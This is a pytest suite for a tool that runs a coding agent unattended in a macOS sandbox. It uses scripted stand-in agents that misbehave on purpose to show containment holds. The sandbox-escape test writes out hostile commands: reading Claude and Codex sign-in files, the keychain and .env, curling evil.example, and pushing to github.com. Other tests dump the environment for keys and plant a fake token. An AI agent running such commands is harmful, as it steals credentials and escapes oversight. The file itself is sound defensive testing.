"""Unattended runs, tried for real: the pinned SleepyToken, the macOS sandbox, and agents
written here to misbehave. No provider is called and no allowance is spent."""

import asyncio
import json
import os
import socket
import subprocess
import uuid
from collections.abc import AsyncIterator, Callable
from datetime import UTC, datetime, time, timedelta
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import pytest
from sqlalchemy.ext.asyncio import AsyncSession

from ray.config import Settings, get_settings
from ray.core import night
from ray.core.jobs import Handler, JobRunner
from ray.db.session import get_sessionmaker
from ray.domain import weekly
from ray.domain.work import NightPolicy, Policy, Route
from ray.integrations import egress, sandbox, sleepytoken
from ray.llm.base import LimitWindow
from ray.schemas import JobRead
from ray.services import job_service, policy_service, provider_service
from ray.services.errors import ServiceError

SECRET = "ghp_" + "a1B2c3D4e5F6g7H8i9J0"
CLAUDE = "claude_cli"
SHELL = (
    "/bin/sh", "/bin/bash", "/bin/cat", "/bin/ls", "/bin/sleep", "/bin/mv", "/bin/ln",
    "/bin/mkdir", "/usr/bin/touch", "/usr/bin/curl", "/usr/bin/nc", "/usr/bin/env",
)  # fmt: skip


def _built() -> bool:
    try:
        sleepytoken.program()
    except ServiceError:
        return False
    return sandbox.available()


real = pytest.mark.skipif(not _built(), reason="needs macOS and scripts/build-sleepytoken")
BUILT = sleepytoken.program() if _built() else None
REAL_AGENT = sleepytoken.agent_for


def git(where: Path, *arguments: str) -> str:
    who = ["-c", "user.name=Test", "-c", "user.email=test@localhost"]
    done = subprocess.run(
        ["git", "-C", str(where), *who, *arguments], check=True, capture_output=True, text=True
    )
    return done.stdout.strip()


class Place:
    """A project, an account with allowance, and a person who is away."""

    def __init__(self, root: Path, user_id: uuid.UUID, patch: pytest.MonkeyPatch) -> None:
        self.root = root
        self.user_id = user_id
        self.patch = patch
        self.project = root / "projects" / "aviary"
        self.runner = JobRunner()
        self.runner.register(night.KIND, Handler(night.carry_out))
        self.idle: timedelta | None = timedelta(hours=3)
        self.left = 60.0
        self.short_left = 90.0
        self.resets_at = datetime.now(UTC) + timedelta(hours=3)
        self.refreshed = 0

    def agent(self, script: str, *, hosts: frozenset[str] = frozenset()) -> None:
        """Whoever is asked for, this shell script is what runs."""
        path = self.root / "agent.sh"
        path.write_text(script)
        agent = sleepytoken.Agent(
            provider=CLAUDE,
            command=("/bin/sh", str(path), "{prompt}"),
            hosts=hosts,
            programs=(*SHELL, str(path)),
        )
        self.patch.setattr(sleepytoken, "agent_for", lambda *_, **__: agent)

    async def refresh(self, session: AsyncSession, registry: object = None) -> None:
        self.refreshed += 1
        await provider_service._save_limits(session, CLAUDE, self.windows(), source="reported")
        await session.commit()

    def windows(self) -> list[LimitWindow]:
        soon = datetime.now(UTC) + timedelta(hours=2)
        return [
            LimitWindow("seven_day", policy_service.WEEK, 100 - self.left, self.resets_at),
            LimitWindow("five_hour", policy_service.SHORT, 100 - self.short_left, soon),
        ]

    async def policy(self, **values: object) -> None:
        always = {"enabled": True, "quiet_from": time.min, "quiet_until": time.max}
        chosen = NightPolicy.model_validate({**always, "providers": [CLAUDE], **values})
        async with get_sessionmaker()() as session:
            await policy_service.write(session, self.user_id, Policy(night=chosen))

    async def add(self, request: str = "add a bird", **values: Any) -> JobRead:
        options = {"title": "Tidy up", "project": "aviary", "approved": True, **values}
        async with get_sessionmaker()() as session:
            job, _ = await night.enqueue(session, self.user_id, request=request, **options)
        return job

    async def read(self, job_id: uuid.UUID) -> JobRead:
        async with get_sessionmaker()() as session:
            return job_service.to_read(await job_service.get(session, job_id))

    async def run(self, job: JobRead) -> JobRead:
        self.runner.start(job.id)
        await self.runner.wait(job.id)
        return await self.read(job.id)

    def folder(self, job: JobRead) -> sleepytoken.Folder:
        return sleepytoken.Folder(self.root / "data" / "night" / str(job.id))

    def branches(self) -> list[str]:
        return git(self.project, "branch", "--format=%(refname:short)").split()


@pytest.fixture
def root(tmp_path: Path) -> Path:
    """By its real name, as the sandbox and SleepyToken will call it."""
    return tmp_path.resolve()


@pytest.fixture
async def place(
    root: Path, user_id: uuid.UUID, monkeypatch: pytest.MonkeyPatch
) -> AsyncIterator[Place]:
    here = Place(root, user_id, monkeypatch)
    here.project.mkdir(parents=True)
    git(here.project, "init", "--quiet", "-b", "main")
    (here.project / "birds.txt").write_text("heron\n")
    git(here.project, "add", ".")
    git(here.project, "commit", "--quiet", "-m", "Start")
    settings = get_settings()
    monkeypatch.setattr(settings, "data_dir", root / "data")
    monkeypatch.setattr(settings, "project_roots", [str(root / "projects")])
    monkeypatch.setattr(settings, "sleepytoken_binary", str(BUILT or ""))
    monkeypatch.setattr(provider_service, "refresh_limits", here.refresh)
    monkeypatch.setattr(night, "get_runner", lambda: here.runner)
    monkeypatch.setattr(night, "_swept", True)
    monkeypatch.setattr(night, "_asked", None)

    async def untouched() -> timedelta | None:
        return here.idle

    monkeypatch.setattr(night, "_untouched_for", untouched)
    monkeypatch.setattr(night, "_LOOK_SECONDS", 0.2)
    monkeypatch.setattr(night, "_PRESENCE_SECONDS", 0.2)
    here.agent("echo stork >> birds.txt; echo 'Added a stork.' > DONE.md")
    await here.policy()
    yield here
    await here.runner.drain()


@pytest.fixture
async def asking(user_id: uuid.UUID) -> AsyncIterator[AsyncSession]:
    """A new one, as every request has. The shared one remembers the user as first made."""
    async with get_sessionmaker()() as new:
        yield new


async def until(condition: Callable[[], bool], seconds: float = 20) -> None:
    """Outside programs cannot set an event, so this looks."""
    for _ in range(int(seconds / 0.05)):
        if condition():
            return
        await asyncio.sleep(0.05)
    raise TimeoutError


def processes(column: str) -> str:
    return subprocess.run(
        ["ps", "-axww", "-o", column], capture_output=True, text=True, check=True
    ).stdout


def running(pid: int) -> bool:
    return any(
        line.split()[0] == str(pid) and not line.split()[1].startswith("Z")
        for line in processes("pid=,stat=").splitlines()
    )


# -- one task, from queue to branch -----------------------------------------------


@real
async def test_an_approved_task_becomes_one_commit_on_a_branch(place: Place) -> None:
    before = git(place.project, "rev-parse", "HEAD")
    job = await place.add(checks=["grep stork birds.txt"])
    after = await place.run(job)

    assert (after.state, after.error) == ("done", "")
    assert after.result == "Added a stork."
    assert after.branch == f"ray/night-{str(job.id)[:8]}"
    assert git(place.project, "show", f"{after.branch}:birds.txt") == "heron\nstork"
    assert git(place.project, "rev-list", "--count", f"main..{after.branch}") == "1"
    assert after.evidence["files"] == ["birds.txt"], "its own notes are not part of the change"
    assert after.evidence["commit"] == git(place.project, "rev-parse", after.branch)
    assert "1 insertion" in str(after.evidence["diff"])
    assert after.evidence["checks"] == [
        {"command": "grep stork birds.txt", "outcome": "passed", "output": "stork"}
    ]
    assert place.folder(job).report() == Path(str(after.evidence["report"]))
    assert after.evidence["base"] == before

    # The person's own checkout was not touched, and nothing was left to work with.
    assert git(place.project, "rev-parse", "HEAD") == before
    assert git(place.project, "status", "--porcelain") == ""
    assert git(place.project, "remote") == ""
    assert not (place.folder(job).root / "processes.json").exists()
    assert place.folder(job).root.stat().st_mode & 0o077 == 0


@real
async def test_the_task_is_never_on_a_command_line(place: Place) -> None:
    place.agent("touch ready; sleep 30")
    words = f"rename the heron {uuid.uuid4().hex}"
    job = await place.add(words)
    place.runner.start(job.id)
    await until((place.folder(job).checkout / "ready").exists)
    everyone = processes("command=")
    assert str(place.folder(job).root) in everyone
    assert words not in everyone
    assert words in (place.folder(job).checkout / "TASK.md").read_text()


@real
async def test_a_failing_check_is_said_plainly(place: Place) -> None:
    job = await place.add(checks=["true", "echo broken; exit 3"])
    after = await place.run(job)
    assert after.state == "needs_you"
    assert "fails: echo broken; exit 3" in after.activity
    assert after.branch in place.branches()


@real
async def test_checks_have_no_network_and_no_sign_in(place: Place) -> None:
    reach = "! /usr/bin/nc -z -w 2 1.1.1.1 443"
    hidden = (
        f"! ls '{Path.home()}' && ! cat '{place.root}/agent.sh' "
        "&& ! env | grep -v RAY_ISOLATED | grep RAY_"
    )
    after = await place.run(await place.add(checks=[reach, hidden]))
    assert (after.state, after.activity.endswith("2 checks passed.")) == ("done", True)


@real
async def test_a_check_that_never_ends_is_ended(place: Place) -> None:
    place.patch.setattr(get_settings(), "night_check_seconds", 1.0)
    after = await place.run(await place.add(checks=["trap '' TERM; sleep 60 & echo $!; wait"]))
    checks: Any = after.evidence["checks"]
    assert checks[0]["outcome"] == "timed out"
    assert not running(int(checks[0]["output"]))


@real
async def test_changes_outside_the_agreed_files_stay_put(place: Place) -> None:
    place.agent("echo x > birds.txt; echo y > other.txt; echo done > DONE.md")
    after = await place.run(await place.add(paths=["birds.*"]))
    assert (after.state, after.evidence["held_back"]) == ("needs_you", ["other.txt"])
    assert place.branches() == ["main"]


@real
async def test_nothing_to_change_is_a_fine_answer(place: Place) -> None:
    place.agent("echo 'It is already so.' > DONE.md")
    after = await place.run(await place.add())
    assert (after.state, after.branch) == ("done", "")


@real
async def test_a_project_with_files_of_the_same_name_is_refused(place: Place) -> None:
    (place.project / "NOTES.md").write_text("mine")
    git(place.project, "add", ".")
    git(place.project, "commit", "--quiet", "-m", "Notes")
    after = await place.run(await place.add())
    assert (after.state, "its own NOTES.md" in after.error) == ("failed", True)


# -- what an agent cannot do ---------------------------------------------------------


@real
async def test_an_agent_cannot_leave_its_folder(place: Place) -> None:
    """Every line tries something and names itself if it worked."""
    vault = place.root / "vault"
    vault.mkdir()
    (vault / "note.md").write_text("hunter2")
    (place.project / ".env").write_text("TOKEN=hunter2")
    home = Path.home()
    with socket.create_server(("127.0.0.1", 0)) as other:
        port = other.getsockname()[1]
        attempts = {
            "wrote beside the run": f"echo no > '{place.root}/outside'",
            "wrote to the run's own records": "echo no > ../base",
            "wrote to the project": f"echo no > '{place.project}/birds.txt'",
            "wrote through a link": f"ln -s '{place.root}' l && echo no > l/outside",
            "wrote to the home folder": f"echo no > '{home}/ray-night-test'",
            "listed the home folder": f"ls '{home}'",
            "read a private note": f"cat '{vault}/note.md'",
            "read a .env file": f"cat '{place.project}/.env'",
            "read the project itself": f"cat '{place.project}/birds.txt'",
            "read Claude's settings": f"cat '{home}/.claude.json'",
            "read Codex's sign-in": f"cat '{home}/.codex/auth.json'",
            "read the keychain": f"cat '{home}/Library/Keychains/login.keychain-db'",
            "asked the keychain": "/usr/bin/security list-keychains",
            "ran AppleScript": "/usr/bin/osascript -e 'return 1'",
            "ran an unlisted program": "/usr/bin/id",
            "asked launchd": "/bin/launchctl list",
            "set a git filter": "echo '[core]' >> .git/config",
            "added a git hook": "mkdir -p .git/hooks && echo x > .git/hooks/pre-commit",
            "moved git away": "mv .git .git2",
            "swapped a folder Ray uses": "mv ../state ../old-state",
            "put a link where Ray writes": f"mv ../home ../temp/h && ln -s '{vault}' ../home",
            "signalled Ray": f"kill -0 {os.getpid()}",
            "reached an address": "curl -sS -m 3 --noproxy '*' https://1.1.1.1",
            "reached a host directly": "curl -sS -m 3 --noproxy '*' https://example.com",
            "reached another port here": f"nc -z -w 2 127.0.0.1 {port}",
            "reached a host off the list": "curl -sS -m 3 https://evil.example",
            "used the proxy for another port": "curl -sS -m 3 https://allowed.example:8443",
            "used the proxy without a tunnel": "curl -sSf -m 3 http://allowed.example/secret",
            "pushed to the project": f"git push 'file://{place.project}' HEAD:refs/heads/x",
            "pushed to the internet": "git push https://github.com/example/example HEAD:x",
        }
        attempts |= {"could work in its own folder": "echo yes > mine && cat mine"}
        lines = [f"if ( {do} ) >> tried.log 2>&1; then echo \"{it}\" >> worked.txt; fi"
                 for it, do in attempts.items()]  # fmt: skip
        place.agent(
            "\n".join(["touch worked.txt", *lines, "echo ok > DONE.md"]),
            hosts=frozenset({"allowed.example"}),
        )
        job = await place.add()
        after = await place.run(job)

    checkout = place.folder(job).checkout
    assert after.state == "done", "it got to the end, so every line was tried"
    assert (checkout / "worked.txt").read_text() == "could work in its own folder\n"
    assert (checkout / "tried.log").read_text().count("\n") >= len(attempts) - 5
    assert "hunter2" not in (checkout / "tried.log").read_text()
    assert not (place.root / "outside").exists()
    assert not (Path.home() / "ray-night-test").exists()
    assert git(place.project, "show", "HEAD:birds.txt") == "heron"
    assert (place.project / "birds.txt").read_text() == "heron\n"
    refused: Any = after.evidence["refused_hosts"]
    assert {"evil.example", "allowed.example", "github.com"} <= set(refused)
    assert "secret" not in json.dumps(after.evidence), "only names are kept, not addresses"


@real
async def test_nothing_of_rays_environment_reaches_the_agent(place: Place) -> None:
    place.patch.setenv("RAY_API_TOKEN", "leaked-token")
    place.patch.setenv("ANTHROPIC_API_KEY", "leaked-key")
    place.agent("env > seen.txt; echo ok > DONE.md")
    job = await place.add()
    await place.run(job)
    seen = (place.folder(job).checkout / "seen.txt").read_text()
    assert "leaked" not in seen
    assert f"HOME={place.folder(job).home}" in seen


@real
async def test_links_left_behind_lead_nowhere(place: Place) -> None:
    """Ray reads and prepares these folders from outside the sandbox."""
    vault = place.root / "vault"
    (vault / "Keychains").mkdir(parents=True)
    (vault / "Keychains" / "login.keychain-db").write_text("precious")
    (vault / "note.md").write_text("hunter2")
    place.agent(
        f"ln -s '{vault}' \"$HOME/Library\"; ln -s '{vault}/note.md' DONE.md;"
        f"ln -s '{vault}' ../out/9999; echo x > birds.txt; exit 1"
    )
    job = await place.add()
    folder = place.folder(job)
    after = await place.run(job)
    assert "hunter2" not in after.model_dump_json()
    assert folder.read(folder.checkout / "DONE.md") == ""
    assert (folder.home / "Library").is_symlink(), "or this proves nothing"

    await folder.prepare(place.project, title="T", request="x", spec="x")
    agent = sleepytoken.agent_for(CLAUDE)
    keychain = sleepytoken.Agent(agent.provider, agent.command, agent.hosts, agent.programs, True)
    run = await sleepytoken.start(folder, keychain, minutes=1, egress={})
    await run.stop()
    assert (vault / "Keychains" / "login.keychain-db").read_text() == "precious"


@real
async def test_a_secret_in_the_change_holds_it_back(place: Place) -> None:
    place.agent(f"echo 'token = {SECRET}' > settings.ini; echo 'Used {SECRET}' > DONE.md")
    job = await place.add()
    after = await place.run(job)
    assert after.state == "needs_you"
    assert after.evidence["held_back"] == ["GitHub token"]
    assert place.branches() == ["main"]
    assert SECRET not in after.model_dump_json()
    assert SECRET in (place.folder(job).checkout / "settings.ini").read_text(), "kept to look at"


@real
async def test_rays_own_secrets_are_recognised(place: Place) -> None:
    place.patch.setattr(get_settings(), "notion_token", "plain words nobody would match")
    place.agent("echo 'plain words nobody would match' > x; echo ok > DONE.md")
    after = await place.run(await place.add())
    assert after.evidence["held_back"] == ["one of Ray's own credentials"]


@real
async def test_a_changed_runner_is_not_run(place: Place) -> None:
    assert BUILT is not None
    copy = place.root / "tool" / "sleepytoken"
    copy.parent.mkdir()
    copy.write_bytes(BUILT.read_bytes() + b"x")
    copy.with_name("SHA256").write_text(BUILT.with_name("SHA256").read_text())
    place.patch.setattr(get_settings(), "sleepytoken_binary", str(copy))
    with pytest.raises(ServiceError, match="changed since it was built"):
        sleepytoken.program()
    after = await place.run(await place.add())
    assert (after.state, "changed" in after.activity) == ("queued", True)


@real
def test_sleepytoken_is_given_one_agent_and_no_sources(tmp_path: Path) -> None:
    assert BUILT is not None
    folder = sleepytoken.Folder(tmp_path)
    agent = sleepytoken.Agent(CLAUDE, ("/bin/sh", "{prompt}"), frozenset())
    config = tmp_path / "config.toml"
    config.write_text(sleepytoken._configuration(folder, agent))

    def ask(*arguments: str) -> Any:
        done = subprocess.run(
            [str(BUILT), "--config", str(config), *arguments, "--json"],
            env={"HOME": str(tmp_path), "SLEEPYTOKEN_HOME": str(tmp_path), "PATH": "/usr/bin:/bin"},
            capture_output=True, text=True, check=True,
        )  # fmt: skip
        return json.loads(done.stdout)

    assert ask("ideas") == []
    assert [a["name"] for a in ask("status")["agents"] if a["enabled"]] == ["ray"]


# -- stopping, and going on -------------------------------------------------------------

STUBBORN = """
if [ -f half.txt ]; then echo second >> half.txt; echo 'Both halves.' > DONE.md; exit; fi
echo first > half.txt
trap '' TERM
(trap '' TERM; while :; do sleep 1; done) & echo $! > child.pid
while :; do sleep 1; done
"""


async def begin(place: Place) -> tuple[JobRead, int]:
    place.agent(STUBBORN)
    job = await place.add()
    place.runner.start(job.id)
    child = place.folder(job).checkout / "child.pid"
    await until(lambda: child.is_file() and bool(child.read_text().strip()))
    return job, int(child.read_text())


async def ended(place: Place, job: JobRead, child: int) -> JobRead:
    await place.runner.wait(job.id)
    assert not running(child), "a child that ignores being asked to stop is killed"
    inside = place.folder(job).checkout
    assert git(inside, "show", "HEAD:half.txt") == "first", "its work was saved"
    assert place.branches() == ["main"], "half a change is not handed over"
    return await place.read(job.id)


@real
async def test_a_pause_stops_everything_and_a_resume_goes_on(place: Place) -> None:
    job, child = await begin(place)
    await place.runner.act(place.user_id, job.id, "pause")
    after = await ended(place, job, child)
    assert after.state == "paused"
    await place.runner.act(place.user_id, job.id, "resume")
    await place.runner.wait(job.id)
    done = await place.read(job.id)
    assert (done.state, done.result) == ("done", "Both halves.")
    assert git(place.project, "show", f"{done.branch}:half.txt") == "first\nsecond"
    assert done.evidence["starts"] == 2


@real
async def test_it_stops_when_the_person_comes_back(place: Place) -> None:
    job, child = await begin(place)
    place.idle = timedelta(0)
    # The first seconds of a run cannot be told apart from the last touch before it.
    after = await ended(place, job, child)
    assert (after.state, after.evidence["stopped"]) == ("queued", "You came back.")
    place.idle = timedelta(hours=2)
    assert (await place.run(job)).state == "done"


@real
@pytest.mark.parametrize(
    ("change", "reason"),
    [
        ({"left": 4.0}, "week's allowance"),
        ({"short_left": 9.0}, "five-hour allowance"),
        ({"resets_at": datetime.now(UTC) + timedelta(days=7), "left": 100.0}, "reset time changed"),
    ],
)
async def test_it_stops_when_a_balance_says_so(
    place: Place, change: dict[str, Any], reason: str
) -> None:
    place.patch.setattr(night, "_ALLOWANCE_SECONDS", 0.3)

    async def read_limits() -> list[LimitWindow]:
        return place.windows()

    registry = SimpleNamespace(get=lambda _: SimpleNamespace(read_limits=read_limits))
    place.patch.setattr(night, "get_registry", lambda: registry)
    job, child = await begin(place)
    for name, value in change.items():
        setattr(place, name, value)
    after = await ended(place, job, child)
    assert after.state == "queued"
    assert reason in str(after.evidence["stopped"])


@real
async def test_pausing_unattended_work_ends_a_run(place: Place) -> None:
    place.patch.setattr(night, "_ALLOWANCE_SECONDS", 0.3)

    async def read_limits() -> list[LimitWindow]:
        return place.windows()

    registry = SimpleNamespace(get=lambda _: SimpleNamespace(read_limits=read_limits))
    place.patch.setattr(night, "get_registry", lambda: registry)
    job, child = await begin(place)
    await place.policy(paused=True)
    after = await ended(place, job, child)
    assert (after.state, after.evidence["stopped"]) == ("queued", "You paused unattended work.")


@real
async def test_a_manual_run_ends_at_its_cutoff(place: Place, asking: AsyncSession) -> None:
    place.patch.setattr(weekly, "LEAST_MINUTES", 0)
    place.idle = timedelta(0)
    place.agent(STUBBORN)
    await place.policy(enabled=False)
    job = await place.add()
    cutoff = datetime.now(UTC) + timedelta(seconds=4)
    started = await night.start_now(asking, place.user_id, until=cutoff)
    assert started.id == job.id
    await place.runner.wait(job.id)
    after = await place.read(job.id)
    assert (after.state, after.evidence["stopped"]) == ("queued", "It reached its cutoff.")
    assert "manual_until" not in after.contract, "the person's yes was for one run"
    assert datetime.now(UTC) - cutoff < timedelta(seconds=20)
    assert "turned off" in (await place.run(job)).activity


@real
async def test_an_account_at_its_limit_is_left_alone(place: Place) -> None:
    place.agent('echo x >> birds.txt; echo "You\'ve hit your weekly limit"; exit 1')
    after = await place.run(await place.add())
    assert (after.state, after.evidence["stopped"]) == ("queued", "The account reached its limit.")


@real
async def test_an_agent_that_gives_up_has_failed(place: Place) -> None:
    place.agent("echo 'no idea'; exit 4")
    after = await place.run(await place.add())
    assert (after.state, after.error) == ("failed", "exit 4: no idea")


@real
async def test_a_crash_leaves_something_to_go_on_with(place: Place) -> None:
    """Ray dies mid-run: its runner is still there, git was killed, and nobody settled."""
    place.agent(STUBBORN)
    job = await place.add()
    folder = place.folder(job)
    await folder.prepare(place.project, title="Tidy up", request="x", spec="x")
    lost = await sleepytoken.start(folder, sleepytoken.agent_for(CLAUDE), minutes=5, egress={})
    await until((folder.checkout / "child.pid").is_file)
    await lost._tree.look()
    (folder.checkout / ".git" / "index.lock").touch()
    async with get_sessionmaker()() as session:
        await job_service.claim(session, job.id, "a process that died")
        old = datetime.now(UTC) - timedelta(minutes=5)
        await job_service.note(session, job.id, heartbeat_at=old)
        await place.runner.recover()
    assert (await place.read(job.id)).state == "interrupted"

    place.patch.setattr(night, "_swept", False)
    await night.tick()
    await until(lambda: not running(lost._process.pid))
    assert not running(int((folder.checkout / "child.pid").read_text()))
    assert (await place.read(job.id)).state == "interrupted", "the person decides"

    await place.runner.act(place.user_id, job.id, "resume")
    await place.runner.wait(job.id)
    after = await place.read(job.id)
    assert after.state == "done"
    assert git(place.project, "show", f"{after.branch}:half.txt") == "first\nsecond"


@real
async def test_a_task_that_never_finishes_comes_back_to_the_person(place: Place) -> None:
    job = await place.add()
    async with get_sessionmaker()() as session:
        await job_service.note(session, job.id, evidence={"starts": 6})
    assert (await place.run(job)).state == "needs_you"


# -- the schedule ------------------------------------------------------------------------


@real
async def test_nothing_starts_unless_it_is_turned_on(place: Place) -> None:
    await place.policy(enabled=False)
    await place.add()
    await night.tick()
    assert (place.runner.running, place.refreshed) == ((), 0)


@real
async def test_one_task_starts_and_no_second_beside_it(place: Place) -> None:
    place.agent("sleep 30")
    first, second = await place.add("first"), await place.add("second")
    await night.tick()
    assert place.runner.running == (first.id,)
    await until((place.folder(first).root / "run.log").exists)
    await night.tick()
    assert place.runner.running == (first.id,)
    # Even when something else starts it, a second one steps back.
    assert "Another unattended run" in (await place.run(second)).activity


@real
async def test_a_lost_run_does_not_block_the_next_for_ever(place: Place) -> None:
    lost, waiting = await place.add("lost"), await place.add("waiting")
    async with get_sessionmaker()() as session:
        await job_service.claim(session, lost.id, "a process that died")
        await night.tick()
        assert place.runner.running == ()
        old = datetime.now(UTC) - timedelta(minutes=5)
        await job_service.note(session, lost.id, heartbeat_at=old)
    await night.tick()
    assert place.runner.running == (waiting.id,)


@real
async def test_the_new_week_is_left_alone(place: Place) -> None:
    place.left = 100
    place.resets_at = datetime.now(UTC) + timedelta(days=6, hours=23)
    job = await place.add()
    for _ in range(3):
        await night.tick()
    assert place.runner.running == ()
    assert place.refreshed == 1, "nobody is asked every minute"
    assert "weekly reset is 7 days away" in (await place.run(job)).activity


@real
async def test_an_unapproved_task_never_runs(place: Place, asking: AsyncSession) -> None:
    job = await place.add(approved=False)
    await night.tick()
    assert place.runner.running == ()
    with pytest.raises(ServiceError, match="No approved task"):
        await night.start_now(
            asking, place.user_id, until=datetime.now(UTC) + timedelta(hours=1), job_id=job.id
        )
    assert (await place.run(job)).state == "needs_you"


# -- asking for it ---------------------------------------------------------------------------


async def test_the_same_task_is_queued_once(place: Place, asking: AsyncSession) -> None:
    place.agent("")
    ask: dict[str, Any] = {"title": "T", "request": "same", "project": "aviary"}
    first, new = await night.enqueue(asking, place.user_id, approved=False, **ask)
    again, newer = await night.enqueue(asking, place.user_id, approved=True, **ask)
    assert (new, newer, first.id == again.id) == (True, False, True)
    assert (first.contract["approved"], again.contract["approved"]) == (False, True)
    later, _ = await night.enqueue(asking, place.user_id, approved=False, **ask)
    assert later.contract["approved"] is True, "asking again does not withdraw a yes"


async def test_a_task_with_a_secret_is_not_queued(place: Place) -> None:
    with pytest.raises(ServiceError, match="GitHub token") as refused:
        await place.add(f"use {SECRET}")
    assert SECRET not in str(refused.value)


async def test_an_account_that_cannot_be_held_in_is_refused(place: Place) -> None:
    place.patch.setattr(sleepytoken, "agent_for", REAL_AGENT)
    with pytest.raises(ServiceError, match="sign-in file"):
        await place.add(route=Route(provider="codex_cli"))
    with pytest.raises(ServiceError, match="no enforced way"):
        await place.add(route=Route(provider="grok_cli"))


@real
async def test_a_dry_run_shows_balances_and_starts_nothing(
    place: Place, asking: AsyncSession
) -> None:
    job = await place.add()
    seen = await night.preview(asking, place.user_id)
    assert seen.task is not None
    assert (seen.task.id, seen.provider, seen.waiting) == (job.id, CLAUDE, 1)
    assert seen.until is not None
    assert '"Tidy up" until' in seen.text
    assert "60% of the week left" in seen.text
    assert "projection: about" in seen.text
    assert place.runner.running == ()

    place.left = 3
    await place.policy(enabled=False)
    refused = await night.preview(asking, place.user_id)
    assert (refused.provider, refused.until) == ("", None)
    assert "turned off" in refused.text
    assert "kept for you right now" in refused.text


@real
async def test_a_manual_start_says_why_it_cannot(place: Place, asking: AsyncSession) -> None:
    await place.add()
    place.left = 2
    until_then = datetime.now(UTC) + timedelta(hours=1)
    with pytest.raises(ServiceError, match="kept for you"):
        await night.start_now(asking, place.user_id, until=until_then)
    with pytest.raises(ServiceError, match="timezone"):
        await night.start_now(asking, place.user_id, until=datetime(2026, 1, 1))


@real
async def test_the_report_says_what_shipped(place: Place, asking: AsyncSession) -> None:
    assert (await night.report(asking, place.user_id)).jobs == ()
    done = await place.run(await place.add("one"))
    place.agent("exit 1")
    await place.run(await place.add("two"))
    said = await night.report(asking, place.user_id)
    assert len(said.jobs) == 2
    assert said.text.startswith("1 of 2 finished.")
    assert done.branch in said.text


# -- Claude, and the way out -------------------------------------------------------------------


def test_claude_gets_file_tools_and_nothing_else(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(get_settings(), "claude_cli_binary", "claude")
    monkeypatch.setattr(sleepytoken, "_native", lambda name: f"/opt/{name}")
    agent = sleepytoken.agent_for(CLAUDE, model="haiku", effort="low")
    tools = agent.command[agent.command.index("--tools") + 1]
    assert tools == "Read,Grep,Glob,Edit,Write"
    assert agent.hosts == {"api.anthropic.com"}
    assert agent.programs == ("/opt/claude", "/usr/bin/security")
    assert agent.command[-4:] == ("--model", "haiku", "--effort", "low")


def test_a_cli_that_is_a_script_is_refused(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    script = tmp_path / "claude"
    script.write_text("#!/usr/bin/env node\n")
    script.chmod(0o755)
    monkeypatch.setattr(get_settings(), "claude_cli_binary", str(script))
    with pytest.raises(ServiceError, match="is a script"):
        sleepytoken.agent_for(CLAUDE)


async def test_unattended_work_is_off_by_default() -> None:
    assert Policy().night.enabled is False
    assert Settings.model_fields["sleepytoken_binary"].default == ""


@pytest.mark.skipif(bool(os.environ.get(sandbox.NESTED)), reason="no local network in the sandbox")
async def test_the_proxy_carries_only_what_it_was_given(monkeypatch: pytest.MonkeyPatch) -> None:
    async def far(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        writer.write(b"echo:" + await reader.readexactly(4))
        writer.close()

    server = await asyncio.start_server(far, "127.0.0.1", 0)
    port = server.sockets[0].getsockname()[1]
    asked: list[str] = []

    async def connect(host: str) -> Any:
        asked.append(host)
        return await asyncio.open_connection("127.0.0.1", port)

    monkeypatch.setattr(egress, "_connect", connect)

    async def say(out: egress.Egress, head: bytes, then: bytes = b"") -> bytes:
        reader, writer = await asyncio.open_connection("127.0.0.1", out.port)
        writer.write(head + b"\r\n\r\n")
        line = await reader.readline()
        if b"200" in line:
            await reader.readline()
            writer.write(then)
            line += await reader.read()
        writer.close()
        return line

    async with server, egress.allowing(["good.example"]) as out:
        good = await say(out, b"CONNECT Good.Example:443 HTTP/1.1", b"ping")
        assert good.endswith(b"echo:ping")
        for head in (
            b"CONNECT bad.example:443 HTTP/1.1",
            b"CONNECT good.example.bad.example:443 HTTP/1.1",
            b"CONNECT good.example:22 HTTP/1.1",
            b"CONNECT good.example@bad.example:443 HTTP/1.1",
            b"GET http://good.example/?secret=1 HTTP/1.1",
        ):
            assert b"403" in await say(out, head), head
        assert asked == ["good.example"]
        assert "secret" not in "".join(out.refused)
    with pytest.raises(OSError):
        await asyncio.open_connection("127.0.0.1", out.port)
